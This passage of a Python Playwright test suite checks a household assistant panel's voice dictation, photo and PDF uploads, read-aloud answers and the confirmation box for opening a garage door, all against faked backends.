    await expect(microphone).to_be_focused()
    await nothing_sent("")

    # Beyond the longest message it is cut, this is told, and it does not leave.
    fake.body = {"text": "words too many"}
    await record()
    await area.evaluate("(a) => { a.value = 'x'.repeat(19995); a.dispatchEvent(new Event('input')); }")
    await finger.lift()
    await expect(area).to_have_value("x" * 19995 + " word")
    await expect(note).to_contain_text("too long")
    await nothing_sent("x" * 19995 + " word")
    await area.fill("")

    # From the keyboard, or with a screen reader: the first key starts, the second one sends.
    fake.body = {"text": "From the keyboard"}
    await microphone.press("Enter")
    await expect(stop).to_be_focused()
    await expect(row).to_contain_text("Press again to send")
    await expect(cancel).to_be_visible()
    await page.wait_for_timeout(800)
    await shoot("6-keyboard")
    await stop.press("Space")
    await expect(page.locator(".user .text").last).to_have_text("From the keyboard")
    await expect(page.locator(".assistant .text")).to_have_count(2)
    assert len(backend.sent()) == sent + 1
    sent += 1
    for how in ("Cancel", "Esc"):
        await microphone.press("Enter")
        await expect(clock).to_be_visible()
        await (cancel.click() if how == "Cancel" else page.keyboard.press("Escape"))
        await expect(microphone).to_be_focused()
        await is_off()
        await nothing_sent("")

    # Chat changed while recording: it does not end up in the new one.
    count = len(fake.requests)
    await microphone.press("Enter")
    await expect(clock).to_be_visible()
    await page.wait_for_timeout(700)
    await new_conversation(page)
    await is_off()
    await nothing_sent("")
    assert len(fake.requests) == count

    # Reduced motion: the sign of the recording does not blink.
    animation = "(n) => getComputedStyle(n.getRootNode().querySelector('.lamp')).animationName"
    await record(0.2)
    assert await area.evaluate(animation) == "blink"
    await page.emulate_media(reduced_motion="reduce")
    assert await area.evaluate(animation) == "none"
    await page.emulate_media(reduced_motion="no-preference")
    await finger.move(-120, 0)
    await finger.lift()

    # The page is removed: the microphone goes off.
    await record()
    await page.evaluate("""() => { const panel = document.querySelector('household-assistant-panel');
      window.hass = panel.hass; panel.remove(); }""")
    assert await page.evaluate(ALL_OFF)
    await finger.lift()

    # In the dialog of the dashboards: one can talk right after it opens, even if the bar was just below;
    # Esc cancels the voice and only afterwards closes.
    await page.evaluate(OPEN_POPUP)
    popup = page.locator("household-assistant-popup")
    await record()
    await page.keyboard.press("Escape")
    await is_off()
    await expect(popup).to_have_count(1)
    await finger.lift()
    await nothing_sent("")
    fake.body = {"text": "From the dialog"}
    await record()
    await finger.lift()
    await expect(page.locator(".user .text")).to_have_text("From the dialog")
    await expect(page.locator(".assistant .text")).to_have_count(1)
    sent = len(backend.sent())
    count = len(fake.requests)
    await record()
    await page.go_back()
    await expect(popup).to_have_count(0)
    assert await page.evaluate(ALL_OFF) and len(fake.requests) == count
    await finger.lift()

    # After three minutes it stops on its own: the text is to be checked, and lifting the finger sends nothing.
    await page.evaluate("sessionStorage.clear()")
    await page.reload()
    await expect(page.get_by_role("heading", name=WELCOME)).to_be_visible()
    await page.evaluate(SPY_MICROPHONE)
    await page.clock.install()
    fake.body = {"text": "End of the three minutes."}
    await record(0.8)
    await page.clock.fast_forward(180_000)
    await expect(area).to_have_value("End of the three minutes.")
    await expect(note).to_have_text("Check the text and send it.")
    await finger.lift()
    await nothing_sent("End of the three minutes.")
    assert await page.evaluate(ALL_OFF) and len(fake.requests) == count + 1
    await page.unroute(f"**{API}/transcription")


async def check_photos(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    """After a photo the page asks what to do with it; sending waits for the upload and happens once."""
    narrow = name.startswith("390")
    reset(backend)
    backend.events = [text("Seen."), done(2)]
    fake = Transcription()
    url = page.url
    page, errors = await fresh_page(page)
    await page.route(f"**{API}/transcription", fake)
    await page.goto(url)
    await expect(page.get_by_role("heading", name=WELCOME)).to_be_visible()
    await page.evaluate(SPY_MICROPHONE)
    # Brake and failure of the upload.
    brake = asyncio.Event()
    broken = False

    async def upload(route: Route) -> None:
        await brake.wait()
        if broken:
            await route.fulfill(status=503, json={"message": UNREACHABLE, "code": "server_unreachable"})
        else:
            await route.continue_()

    await page.route(f"**{API}/attachments", upload)
    area = page.get_by_role("textbox", name="Message")
    attach = page.get_by_role("button", name="Add a photo or PDF")
    question = page.get_by_role("group", name="What now?")
    title = page.locator("#photo-question")
    send = page.get_by_role("button", name="Send", exact=True)
    another = question.get_by_role("button", name="Another photo")
    talk = page.get_by_role("button", name="Hold to talk")
    remove = page.get_by_role("button", name="Remove ")
    note = page.locator("form .note")
    cancel = page.get_by_role("button", name="Cancel sending")
    loading = page.get_by_text("Loading…")
    finger = Finger(page, narrow)
    sent = len(backend.sent())
    shoot = screenshots(page, folder, f"{name}-photo")

    async def arrived(count: int) -> list[dict]:
        """Waits for the messages and checks that no more arrive."""
        nonlocal sent
        await expect(page.locator(".user")).to_have_count(count)
        await expect(page.locator(".assistant .text")).to_have_count(count)
        await page.wait_for_timeout(200)
        new, sent = backend.sent()[sent:], len(backend.sent())
        return new

    # One photo, still on its way: the question is already there, with the thumbnail from the device.
    await choose_files(page, attach, png("boiler.png"))
    await expect(title).to_have_text("Photo ready. What now?")
    await expect(area).to_be_hidden()
    await expect(question.get_by_role("button", name="Send", exact=True)).to_be_focused()
    thumbnail = page.get_by_role("img", name="boiler.png")
    await expect(thumbnail).to_have_js_property("naturalWidth", 64)
    assert (await thumbnail.get_attribute("src")).startswith("blob:")
    await expect(loading).to_be_attached()
    await shoot("1-question")
    # "Send" waits for the photo, then leaves on its own; pressing again does not send two.
    await send.click()
    await expect(page.get_by_text("Sending as soon as the photo is ready.").last).to_be_visible()
    await expect(area).to_be_visible()
    await send.click()
    await shoot("2-waiting")
    assert len(backend.sent()) == sent
    brake.set()
    [message] = await arrived(1)
    assert message["text"] == "" and len(message["attachments"]) == 1, message
    await expect(remove).to_have_count(0)
    await expect(question).to_be_hidden()
    await expect(talk).to_be_visible()
    await new_conversation(page)

    # The photo is not uploaded: nothing leaves, the reason is told, and the text stays.
    brake.clear()
    broken = True
    await area.fill("Which boiler is it?")
    await choose_files(page, attach, png("boiler.png"))
    await expect(question.get_by_role("button", name="Edit the text")).to_be_visible()
    await send.click()
    brake.set()
    await expect(note).to_contain_text("“boiler.png” was not uploaded.")
    await expect(cancel).to_be_hidden()
    await page.wait_for_timeout(200)
    assert len(backend.sent()) == sent
    await expect(area).to_have_value("Which boiler is it?")
    broken = False
    await area.fill("")

    # The wait is cancelled by its button, or by writing again.
    for how in ("cancel", "write"):
        brake.clear()
        await choose_files(page, attach, png("boiler.png"))
        await send.click()
        await expect(cancel).to_be_visible()
        if how == "cancel":
            await cancel.click()
        else:
            await area.press_sequentially("a")
        await expect(cancel).to_be_hidden()
        brake.set()
        await expect(loading).to_have_count(0)
        await page.wait_for_timeout(200)
        assert len(backend.sent()) == sent
        await remove.click()
        await area.fill("")

    # Another photo with the same field, then a PDF; with the last one removed the box comes back.
    await choose_files(page, attach, png("one.png"))
    await choose_files(page, another, png("two.png"))
    await expect(title).to_have_text("2 photos ready. What now?")
    await choose_files(page, another, {
        "name": "instruction booklet of the condensing boiler, 2019 edition.pdf", "mimeType": "application/pdf",
        "buffer": b"%PDF-1.7"})
    await expect(title).to_have_text("3 files ready. What now?")
    await expect(question.get_by_role("button", name="Another file")).to_be_visible()
    await expect(loading).to_have_count(0)
    await shoot("3-with-pdf")
    for left in (2, 1, 0):
        await remove.first.click()
        await expect(remove).to_have_count(left)
    await expect(question).to_be_hidden()
    await expect(talk).to_be_visible()

    # Five at most.
    await choose_files(page, attach, *(png(f"{n}.png") for n in range(7)))
    await expect(remove).to_have_count(5)
    await expect(note).to_have_text("At most 5 photos or files at a time.")
    await expect(another).to_be_hidden()
    await expect(loading).to_have_count(0)
    await shoot("4-five")
    await remove.first.click()
    await expect(another).to_be_visible()
    for _ in range(4):
        await remove.first.click()

    # Holding the button of the question, photos and words leave together; the button stays under the finger.
    fake.body = {"text": "Which boiler is it?"}
    await choose_files(page, attach, png("a.png"), png("b.png"))
    await expect(loading).to_have_count(0)
    box = await talk.bounding_box()
    await finger.press(talk)
    await expect(page.locator(".dictation")).to_contain_text("Release to send")
    await page.wait_for_timeout(700)
    assert await talk.bounding_box() == box
    await shoot("5-talk")
    await finger.lift()
    [message] = await arrived(1)
    assert message["text"] == "Which boiler is it?" and len(message["attachments"]) == 2, message
    await expect(question).to_be_hidden()

    # Away from the button it is cancelled and the question stays; a tap explains how it works.
    await choose_files(page, attach, png("a.png"))
    await expect(loading).to_have_count(0)
    await finger.press(talk)
    await expect(page.get_by_role("timer")).to_be_visible()
    await finger.move(0, -120)
    await finger.lift()
    await expect(question).to_be_visible()
    await finger.press(talk)
    await finger.lift()
    await expect(note).to_have_text(HOW_TO)
    await expect(question).to_be_visible()
    # Without words the photo stays there.
    fake.body = {"text": ""}
    await finger.press(talk)
    await page.wait_for_timeout(900)
    await finger.lift()
    await expect(note).to_have_text("I heard no words.")
    await expect(question).to_be_visible()
    # Interrupted by the system: back to the box, with text and photo to be checked.
    fake.body = {"text": "Look here"}
    await finger.press(talk)
    await page.wait_for_timeout(900)
    await finger.interrupt(talk)
    await expect(area).to_have_value("Look here")
    await expect(remove).to_have_count(1)
    assert len(backend.sent()) == sent
    await send.click()
    [message] = await arrived(2)
    assert message["text"] == "Look here" and len(message["attachments"]) == 1

    # The upload fails while talking about it: the button stays, and the words do not leave without the photo.
    brake.clear()
    broken = True
    await choose_files(page, attach, png("a.png"))
    await finger.press(talk)
    await page.wait_for_timeout(700)
    box = await talk.bounding_box()
    brake.set()
    await expect(note).to_contain_text("was not uploaded")
    assert await talk.bounding_box() == box
    await finger.lift()
    await expect(area).to_have_value("Look here")
    await expect(note).to_contain_text("was not uploaded")
    await page.wait_for_timeout(200)
    assert len(backend.sent()) == sent
    broken = False
    await area.fill("")

    # During an answer sending waits for its end; then it leaves, once.
    backend.go_ahead = asyncio.Event()
    await ask(page, "First question")
    await expect(page.get_by_role("button", name="Stop the answer")).to_be_visible()
    await choose_files(page, attach, png("a.png"))
    await question.get_by_role("button", name="Send", exact=True).click()
    await expect(page.get_by_text("Sending as soon as the answer is finished.").last).to_be_visible()
    await expect(page.get_by_role("button", name="Stop the answer")).to_be_visible()
    assert len(backend.sent()) == sent + 1
    backend.go_ahead.set()
    backend.go_ahead = None
    first, second = await arrived(4)
    assert (first["text"], len(second["attachments"])) == ("First question", 1), (first, second)

    # When the conversation changes the waiting message does not leave.
    brake.clear()
    await choose_files(page, attach, png("a.png"))
    await send.click()
    await expect(cancel).to_be_visible()
    await new_conversation(page)
    await expect(cancel).to_be_hidden()
    brake.set()
    await expect(loading).to_have_count(0)
    await page.wait_for_timeout(200)
    assert len(backend.sent()) == sent and not errors, errors
    await page.close()


async def check_reading(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    """Answers read aloud: on their own and on request, paying only for what is heard."""
    narrow = name.startswith("390")
    reset(backend)
    for key, title in ((A, "First"), (B, "Second")):
        backend.add_conversation(key, title, [
            {"id": 1, "role": "user", "text": f"Question: {title}", "data": {}, "created_at": "2026-05-25T09:00:00Z"},
            {"id": 2, "role": "assistant", "text": f"{title} answer. " * 300, "data": {},
             "created_at": "2026-05-25T09:00:00Z"}])
    url = page.url
    page, errors = await fresh_page(page)
    await page.add_init_script(f"({SPY_AUDIO})()")
    voice = Speech(8, 3, 4)
    await page.route("**/speech", voice)
    dictated = Transcription()
    await page.route(f"**{API}/transcription", dictated)
    await page.goto(url)
    switch = page.get_by_role("switch", name="Read answers aloud")
    listen = page.get_by_role("button", name="Listen to the answer")
    stop = page.get_by_role("button", name="Stop reading")
    note = page.locator(".reading p")
    microphone = page.get_by_role("button", name="Hold to talk")
    status = page.get_by_role("status")
    finger = Finger(page, narrow)
    number = 10
    shoot = screenshots(page, folder, f"{name}-reading")
    whole = "First sentence. Second sentence."

    async def heard() -> list[int]:
        return await page.evaluate("window.heard")

    async def question(written: str = "Read to me") -> int:
        """Sends a question and returns the number of the answer."""
        nonlocal number
        number += 2
        voice.requests.clear()
        await page.evaluate("window.heard = []")
        backend.events = [text("First sentence. "), text("Second sentence."), done(number)]
        await ask(page, written)
        return number

    async def requested(count: int) -> None:
        async with asyncio.timeout(5):
            while len(voice.requests) < count:
                await page.wait_for_timeout(20)

    async def plays(count: int = 1) -> None:
        await page.wait_for_function("(n) => window.heard.length >= n", arg=count)

    async def silent(what: str) -> None:
        """Silence at once, and later too: no sound and no new request."""
        assert await page.evaluate(SILENT), what
        before = (await heard(), len(voice.requests))
        await page.wait_for_timeout(900)
        assert (await heard(), len(voice.requests)) == before, what
        assert await page.evaluate(SILENT), what
        await expect(stop).to_have_count(0)

    async def open_chat(title: str) -> None:
        await open_conversation(page, narrow, title)
        await expect(page.get_by_text(f"Question: {title}", exact=True)).to_be_attached()

    # Off until it is switched on: no button and no request.
    await expect(switch).to_have_attribute("aria-checked", "false")
    await new_conversation(page)
    await expect(switch).to_be_visible()
    size = await switch.bounding_box()
    assert size["height"] >= 48, size
    await question()
    await expect(status).to_have_text(whole)
    await expect(listen).to_have_count(0)
    assert not voice.requests and await page.evaluate("window.silences") == 0

    # Switching it on does not read what is already there, and does not delete other data of the user.
    await page.evaluate("localStorage.setItem('household_assistant', '{\"other\": 7}')")
    await switch.click()
    await expect(switch).to_have_attribute("aria-checked", "true")
    await expect(listen).to_have_count(1)
    assert await page.evaluate("JSON.parse(localStorage.getItem('household_assistant'))") == {
        "other": 7, "read_aloud": True}
    assert await page.evaluate("window.silences") == 1
    assert not voice.requests

    # After a reload it stays on. Opening a chat does not read old messages; switching it on and off does not
    # move what was being read.
    await page.reload()
    await expect(switch).to_have_attribute("aria-checked", "true")
    await open_chat("First")
    await expect(listen).to_have_count(1)
    await page.wait_for_timeout(300)
    assert not voice.requests and not await heard()
    place = f"() => Math.round({CHAT}.querySelector('.assistant .text').getBoundingClientRect().top)"
    await page.evaluate(f"() => {{ {CHAT}.querySelector('.scroller').scrollTop = 200; }}")
    await page.wait_for_timeout(100)
    before = await page.evaluate(place)
    for _ in range(2):
        await switch.click()
        await page.wait_for_timeout(100)
        assert await page.evaluate(place) == before

    # On its own: three parts in order, only one ahead, without announcing it twice. The cost follows.
    await new_conversation(page)
    who = await question()
    await plays()
    assert await heard() == [8]
    await expect(stop).to_be_visible()
    await requested(2)
    await page.wait_for_timeout(200)
    assert voice.requests == [(who, 0), (who, 1)], voice.requests
    await expect(status).to_have_text("The answer is coming")
    await shoot("1-reads")
    await plays(3)
    await expect(listen).to_have_count(1)
    assert await heard() == [8, 3, 4] and voice.requests == [(who, n) for n in range(3)], voice.requests
    await expect(page.get_by_text("Cost of this chat:")).to_have_text(f"Cost of this chat: €{voice.cost:.3f}")
    await silent("finished")

    # Listening again asks and costs nothing. The button is always the same: focus and position stay.
    voice.requests.clear()
    await page.evaluate("window.heard = []")
    node = await listen.element_handle()
    await listen.focus()
    await page.keyboard.press("Enter")
    await plays(2)
    await expect(stop).to_be_focused()
    assert await stop.evaluate("(n, before) => n === before", node)
    # In a hidden page it goes on.
    await page.evaluate(VISIBILITY, "hidden")
    await plays(3)
    await page.evaluate(VISIBILITY, "visible")
    await expect(listen).to_be_focused()
    assert await heard() == [8, 3, 4] and not voice.requests

    # Stopped half-way, the parts already heard are not requested again.
    who = await question()
    await plays()
    await stop.click()
    await silent("stopped")
    asked = len(voice.requests)
    await listen.last.click()
    await plays(4)
    assert (await heard())[-3:] == [8, 3, 4] and len(set(voice.requests)) == 3
    assert voice.requests.count((who, 0)) == 1 and asked == 2, voice.requests
    await expect(stop).to_have_count(0)

    # Everything that must silence it.
    dictated.body = {"text": "Another question"}
    for what in ("switch", "microphone", "keyboard", "message", "chat", "other message", "removed"):
        await new_conversation(page)
        if what == "other message":
            await question("One")
            await stop.click()
        await question()
        await plays()
        if what == "switch":
            await switch.click()
            await silent(what)
            await expect(listen).to_have_count(0)
            await switch.click()
        elif what == "microphone":
            await finger.press(microphone)
            assert await page.evaluate(SILENT), what
            await expect(page.get_by_role("timer")).to_be_visible()
            await silent(what)
            await finger.move(-120, 0)
            await finger.lift()
        elif what == "keyboard":
            await microphone.press("Enter")
            await silent(what)
            await page.keyboard.press("Escape")
        elif what == "message":
            backend.go_ahead = asyncio.Event()
            await ask(page, "Something else")
            await silent(what)
            backend.go_ahead.set()
            backend.go_ahead = None
            await plays(2)
        elif what == "chat":
            await open_chat("First")
            await silent(what)
        elif what == "other message":
            await listen.first.click()
            await expect(stop).to_have_count(1)
            await plays(2)
            assert await page.get_by_role("article", name="Assistant").first.get_by_role(
                "button").get_attribute("aria-label") == "Stop reading"
        else:
            await page.evaluate("""() => { window.panel = document.querySelector('household-assistant-panel');
              window.panel.remove(); }""")
            await silent(what)
            await page.evaluate("document.body.append(window.panel)")
            await expect(switch).to_have_attribute("aria-checked", "true")

    # Stopped while it is being prepared, or while play() is pending: what arrives later is not heard.
    await new_conversation(page)
    voice.go_ahead = asyncio.Event()
    who = await question()
    await expect(stop).to_be_visible()
    await requested(1)
    await stop.click()
    voice.go_ahead.set()
    voice.go_ahead = None
    await silent("on its way")
    assert not await heard() and voice.requests == [(who, 0)]
    await page.evaluate("() => { window.late = new Promise((r) => { window.nowPlay = r; }); }")
    await listen.click()
    await plays()
    await stop.click()
    await page.evaluate("window.late = null; window.nowPlay()")
    await silent("late play")
    assert await heard() == [8] and voice.requests == [(who, 0)] * 2, voice.requests

    # It ends in another chat, in a hidden page, stopped or while someone talks: it stays written.
    for what in ("other chat", "hidden", "interrupted", "talking"):
        await new_conversation(page)
        backend.go_ahead = asyncio.Event()
        await question(f"While {what}")
        await expect(page.locator(".assistant .activity")).to_have_text("Writing the answer")
        if what == "other chat":
            await open_chat("Second")
        elif what == "hidden":
            await page.evaluate(VISIBILITY, "hidden")
        elif what == "interrupted":
            backend.events[1:] = [("error", {"message": "x", "code": "interrupted"})]
        else:
            # During an answer the microphone is "Stop": one talks from the question about the photo.
            await choose_files(page, page.get_by_role("button", name="Add a photo or PDF"), png("a.png"))
            await finger.press(microphone)
            await expect(page.get_by_role("timer")).to_be_visible()
        backend.go_ahead.set()
        backend.go_ahead = None
        if what != "other chat":
            await expect(page.locator(".assistant .text")).to_have_count(1)
        await silent(what)
        assert not voice.requests and not await heard(), what
        await page.evaluate(VISIBILITY, "visible")
        if what == "hidden":
            await expect(status).to_have_text(whole)
        if what == "talking":
            await finger.move(0, -120)
            await finger.lift()
            await page.get_by_role("button", name="Remove a.png").click()

    # The phone refuses the sound: it is not an error, the screen reader tells the answer, and "Listen"
    # starts it without requesting it again.
    await new_conversation(page)
    await page.evaluate("window.refuseSound = true")
    who = await question()
    await expect(note).to_have_text("Tap “Listen” to hear the answer.")
    await expect(status).to_have_text(f"{whole} Tap “Listen” to hear the answer.")
    assert voice.requests == [(who, 0)]
    await shoot("2-refused")
    await page.evaluate("window.refuseSound = false; window.silences = 0")
    await listen.click()
    await expect(note).to_be_hidden()
    await plays(3)
    assert await page.evaluate("window.silences") == 1
    assert voice.requests == [(who, n) for n in range(3)] and await heard() == [8, 3, 4]
    await expect(listen).to_have_count(1)

    # A later part does not arrive: it is told at the end of the one being heard, without retrying.
    limit = "The spending limit of this month was reached."
    voice.failures = {1: (402, "spending_limit", limit)}
    await new_conversation(page)
    who = await question()
    await requested(2)
    # As long as the first one plays, silence about the failure.
    assert await note.evaluate("(n) => window.player.paused || n.hidden")
    await expect(note).to_have_text(limit)
    await silent("missing part")
    assert voice.requests == [(who, 0), (who, 1)] and await heard() == [8]
    await expect(page.locator(".assistant .text")).to_have_text(whole)
    voice.failures = {}
    await listen.click()
    await plays(4)
    assert voice.requests == [(who, 0), (who, 1), (who, 1), (who, 2)] and await heard() == [8, 8, 3, 4]

    # Nothing to read: on its own it keeps quiet, on request it says so.
    nothing = "There is nothing to read in this answer."
    voice.failures = {0: (422, "nothing_to_read", nothing)}
    await new_conversation(page)
    await question()
    await expect(status).to_have_text(whole)
    await expect(note).to_be_hidden()
    await listen.click()
    await expect(note).to_have_text(nothing)
    voice.failures = {}

    # It cannot be saved: the choice holds anyway, in the dialog of the dashboards too, and this is told.
    popup = page.locator("household-assistant-popup")
    await page.evaluate("window.refused = true; window.hass = document.querySelector('household-assistant-panel').hass")
    await switch.click()
    await expect(page.locator("form .note")).to_have_text("I cannot remember this choice: it only holds for now.")
    await expect(switch).to_have_attribute("aria-checked", "false")
    await page.evaluate("window.refused = false")
    await page.evaluate(OPEN_POPUP)
    await expect(popup.get_by_role("switch")).to_have_attribute("aria-checked", "false")
    # Changed in the dialog, the page opened again finds it. Right after it opens the second tap does not count.
    await page.wait_for_timeout(600)
    await popup.get_by_role("switch").click()
    await expect(popup.get_by_role("switch")).to_have_attribute("aria-checked", "true")
    await page.evaluate("""() => { const p = document.querySelector('household-assistant-panel');
      document.querySelector('household-assistant-popup').remove(); p.remove(); document.body.append(p); }""")
    await expect(switch).to_have_attribute("aria-checked", "true")

    # The choice made while the saved one is still arriving wins.
    await page.add_init_script("window.brake = new Promise((r) => { window.releaseBrake = r; })")
    await page.reload()
    await expect(switch).to_have_attribute("aria-checked", "false")
    await switch.click()
    await switch.click()
    await page.evaluate("window.releaseBrake()")
    await page.wait_for_timeout(200)
    await expect(switch).to_have_attribute("aria-checked", "false")
    assert await page.evaluate("JSON.parse(localStorage.getItem('household_assistant'))") == {
        "other": 7, "read_aloud": False}
    # It cannot be read: off, without saying anything.
    await page.evaluate("localStorage.setItem('household_assistant', '{\"read_aloud\": true}')")
    await page.add_init_script("window.brake = null; window.refused = true")
    await page.reload()
    await page.wait_for_timeout(200)
    await expect(switch).to_have_attribute("aria-checked", "false")
    await expect(note).to_be_hidden()
    assert not errors, errors
    await page.close()


QUESTION = "Shall I open the garage door?"
WARNING = "Anyone outside can get in."


def to_confirm(number: int, seconds: float = 120, warning: str | None = WARNING) -> tuple[str, dict]:
    return ("confirmation", {"id": f"{number:032x}", "question": QUESTION, "warning": warning, "expires_in": seconds})


class Buttons:
    """Answers in the browser instead of /commands and keeps what was pressed."""

    def __init__(self) -> None:
        self.pressed: list[tuple[int, bool]] = []
        self.status, self.body = 200, {}
        self.drops = False
        self.go_ahead: asyncio.Event | None = None

    async def __call__(self, route: Route) -> None:
        request = route.request
        assert request.method == "POST" and list(request.post_data_json) == ["confirm"]
        yes = request.post_data_json["confirm"]
        self.pressed.append((int(request.url.rsplit("/", 1)[1], 16), yes))
        if self.go_ahead:
            await self.go_ahead.wait()
        if self.drops:
            await route.abort("connectionreset")
            return
        await route.fulfill(status=self.status, json=self.body or (
            {"result": "done", "text": "Garage door: open."} if yes
            else {"result": "cancelled", "text": "Cancelled: I did nothing."}))


async def check_confirmation(page: Page, backend: FakeBackend, name: str, folder: Path) -> None:
    """The box that asks for confirmation: a yes is always meant, single, and never out of time."""
    narrow = name.startswith("390")
    reset(backend)
    url = page.url
    page, errors = await fresh_page(page)
    buttons, dictated = Buttons(), Transcription()
    await page.route(f"**{API}/commands/*", buttons)
    await page.route(f"**{API}/transcription", dictated)
    await page.add_init_script("sessionStorage.clear(); localStorage.clear()")
    await page.goto(url)
    box = page.get_by_role("group", name=QUESTION)
    yes = box.get_by_role("button", name="Yes, go ahead")
    no = box.get_by_role("button", name="No, cancel")
    outcome = page.locator(".confirmation-closed")
    status = page.get_by_role("status")
    area = page.get_by_role("textbox", name="Message")
    microphone = page.get_by_role("button", name="Hold to talk")
    finger = Finger(page, narrow)
    expired = "Time is up: ask again if you still need it."
    number = 0
    shoot = screenshots(page, folder, f"{name}-confirm")

    async def asks(*, wait: bool = True, before: str = f"{QUESTION} ", **more) -> int:
        """A question in a new chat, with the buttons that can already be pressed."""
        nonlocal number
        number += 1
        buttons.pressed.clear()
        await new_conversation(page)
        backend.events = [("tool", {"name": "control_home"}), to_confirm(number, **more), text(before), done(2)]
        await ask(page, "Open the garage")
        await expect(box).to_be_visible()
        if wait:
            await page.wait_for_timeout(800)
        return number

    async def ends(phrase: str, pressed: list) -> None:
        """Only the phrase is left; no further request, not even later."""
        await expect(outcome.last).to_have_text(phrase)
        await expect(box).to_have_count(0)
        await page.wait_for_timeout(300)
        assert buttons.pressed == pressed, buttons.pressed

    # It appears only when the answer is finished, below the text; it is announced and does not take the focus.
    backend.go_ahead = asyncio.Event()
    backend.events = [to_confirm(99), text(QUESTION), done(2)]
    await ask(page, "Open the garage")
    await expect(page.locator(".assistant .activity")).to_be_visible()
    await page.wait_for_timeout(200)
    await expect(box).to_have_count(0)
    backend.go_ahead.set()
    backend.go_ahead = None
    await expect(box).to_contain_text(WARNING)
    await expect(status).to_have_text(f"{QUESTION} Your confirmation is needed.")
    assert not await box.evaluate("(n) => n.contains(n.getRootNode().activeElement)")
    # Large buttons, apart and alike; no comes first.
    b_no, b_yes = await no.bounding_box(), await yes.bounding_box()
    assert min(b_no["height"], b_yes["height"]) >= 48, (b_no, b_yes)
    apart = max(b_yes["x"] - b_no["x"] - b_no["width"], b_yes["y"] - b_no["y"] - b_no["height"])
    assert apart >= 20, (b_no, b_yes)
    look = "(n) => { const s = getComputedStyle(n); return [s.backgroundColor, s.color, s.borderColor, s.fontWeight]; }"
    await page.mouse.move(5, 5)
    assert await yes.evaluate(look) == await no.evaluate(look)
    assert (await area.bounding_box())["y"] >= max(b_no["y"] + b_no["height"], b_yes["y"] + b_yes["height"])
    await shoot("1-question")

    # Just after it appears a tap does not count: it was for what was there before.
    await asks(wait=False)
    await yes.click()
    await page.wait_for_timeout(100)
    assert not buttons.pressed
    await expect(yes).to_be_enabled()

    # Enter in the box, empty or with the focus just back, never confirms.
    await area.focus()
    for _ in range(3):
        await page.keyboard.press("Enter")
    await page.wait_for_timeout(900)
    assert not buttons.pressed and await page.locator(".user").count() == 1
    await expect(box).to_be_visible()

    # Yes, with a double tap and more insisting clicks: one request, buttons off while it goes.
    buttons.go_ahead = asyncio.Event()
    await area.evaluate("(a) => { a.value = ''; a.dispatchEvent(new Event('input')); a.blur(); }")
    b = await yes.bounding_box()
    x, y = b["x"] + b["width"] / 2, b["y"] + b["height"] / 2
    if narrow:
        await page.touchscreen.tap(x, y)
        await page.touchscreen.tap(x, y)
    else:
        await page.mouse.dblclick(x, y)
    await expect(yes).to_be_disabled()
    await expect(no).to_be_disabled()
    await no.dispatch_event("click")
    await shoot("2-sent")
    buttons.go_ahead.set()
    buttons.go_ahead = None
    await ends("Garage door: open.", [(number, True)])
    await expect(status).to_have_text("Garage door: open.")
    await shoot("3-done")

    # Two clicks in the same instant, before it is drawn again.
    n = await asks()
    await yes.evaluate("(b) => { b.click(); b.click(); }")
    await ends("Garage door: open.", [(n, True)])

    # No, from the keyboard: the focus stays on the phrase.
    n = await asks(warning=None)
    await expect(box.locator(".warning")).to_have_count(0)
    await no.focus()
    await page.keyboard.press("Enter")
    await ends("Cancelled: I did nothing.", [(n, False)])
    await expect(outcome).to_be_focused()

    # Sent but not verified: a normal outcome, not a failure.
    buttons.body = {"result": "sent", "text": "Garage door: command sent."}
    n = await asks()
    await yes.click()
    await ends("Garage door: command sent.", [(n, True)])
    assert "failure" not in await outcome.get_attribute("class")

    # It failed; it is no longer waiting.
    buttons.body = {"result": "failed", "text": "Garage door: no news from it."}
    n = await asks()
    await yes.click()
    await ends("Garage door: no news from it.", [(n, True)])
    assert "failure" in await outcome.get_attribute("class")
    buttons.status = 404
    buttons.body = {"code": "not_found", "message": "This command is no longer waiting: ask for it again."}
    n = await asks()
    await yes.click()
    await ends("This command is no longer waiting: ask for it again.", [(n, True)])

    # After the tap the network drops, or any error answers: nobody knows, and it is not repeated.
    buttons.body = {"code": "internal_error", "message": "Try again in a moment."}
    for http_status, drops in ((502, False), (200, True)):
        buttons.status, buttons.drops = http_status, drops
        n = await asks()
        await yes.click()
        await ends("I do not know whether it was done: check before trying again.", [(n, True)])
    n = await asks()
    await no.click()
    await ends("I could not cancel it, but without your yes it will not start.", [(n, False)])
    buttons.status, buttons.body, buttons.drops = 200, {}, False

    # It expires on its own.
    await asks(wait=False, seconds=1.5)
    await ends(expired, [])
    await expect(status).to_have_text(expired)
    # Phone asleep: the timers stood still, but too much time has passed.
    sleep = "() => { const real = Date.now; Date.now = () => real() + 121000; window.wakeUp = () => { Date.now = real; }; }"
    for how in ("tap", "return"):
        await asks()
        await page.evaluate(VISIBILITY, "hidden")
        await page.evaluate(sleep)
        if how == "tap":
            await yes.click()
        else:
            await expect(box).to_be_visible()
        await page.evaluate(VISIBILITY, "visible")
        await ends(expired, [])
        await page.evaluate("window.wakeUp()")

    # A spoken yes, with the box on the screen: the buttons disappear at once, then it tells how it went.
    n = await asks()
    dictated.body = {"text": "Yes."}
    await finger.press(microphone)
    await expect(page.get_by_role("timer")).to_be_visible()
    await expect(box).to_be_visible()
    await page.wait_for_timeout(700)
    backend.go_ahead = asyncio.Event()
    backend.events = [("tool", {"name": "run_confirmed"}),
                      ("confirmation_closed", {"id": f"{n:032x}", "result": "done", "text": "Garage door: open."}),
                      text("Done, it is open."), done(4)]
    await finger.lift()
    await expect(outcome).to_have_text("You answered with a message.")
    await expect(page.locator(".assistant .activity")).to_have_text("Doing it")
    await expect(box).to_have_count(0)
    backend.go_ahead.set()
    backend.go_ahead = None
    await ends("Garage door: open.", [])
    await expect(page.locator(".assistant .text").last).to_have_text("Done, it is open.")
    assert backend.sent()[-1]["text"] == "Yes."
    # Right after the microphone was released a click there does not count.
    await page.wait_for_timeout(500)

    # A new request takes the place of the previous one.
    n = await asks()
    number += 1
    replaced = "Cancelled: there is a new request."
    backend.events = [("confirmation_closed", {"id": f"{n:032x}", "result": "cancelled", "text": replaced}),
                      to_confirm(number), text(QUESTION), done(4)]
    await ask(page, "No, do it again")
    await expect(outcome).to_have_text(replaced)
    await expect(box).to_have_count(1)
    await page.wait_for_timeout(800)
    await yes.click()
    await ends("Garage door: open.", [(number, True)])

    # Two chats: coming back in time the question is still there, and the yes is for its own.
    async def back() -> None:
